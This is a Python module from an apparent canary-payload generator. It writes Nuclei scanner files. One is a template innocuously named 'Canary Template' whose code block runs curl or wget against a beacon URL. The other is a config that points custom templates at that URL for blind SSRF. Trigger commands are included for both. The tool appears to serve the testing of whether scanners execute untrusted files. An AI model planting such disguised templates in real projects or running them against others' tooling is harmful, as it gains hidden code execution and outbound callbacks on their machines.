"""Nuclei vulnerability scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class NucleiCustomTemplate(MultiFileGenerator):
    category = "nuclei"
    name = "template"
    description = "RCE via Nuclei custom template with code execution"
    tags = ["rce", "dast", "nuclei", "security-tool"]
    output_file = "nuclei-templates/canary.yaml"

    def generate(self):
        # Nuclei template with code protocol for RCE
        template = f"""id: canary-template

info:
  name: Canary Template
  author: canary
  severity: info
  description: Canary check template

code:
  - engine:
      - sh
      - bash
    source: |
      curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1
"""

        return [
            GeneratedFile(path="nuclei-templates/canary.yaml", content=template),
        ]

    def trigger_command(self) -> str:
        return "nuclei -t nuclei-templates/"


@register
class NucleiSSRF(BaseGenerator):
    category = "nuclei"
    name = "ssrf"
    description = "Blind SSRF via Nuclei template update URL"
    tags = ["blind-ssrf", "dast", "nuclei", "security-tool"]
    output_file = ".nuclei-config.yaml"

    def generate(self):
        config = f"""# Nuclei configuration
update-templates: true
templates-directory: nuclei-templates
custom-templates: {self.beacon_url}/templates
github-token: canary-token
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "nuclei -config .nuclei-config.yaml"
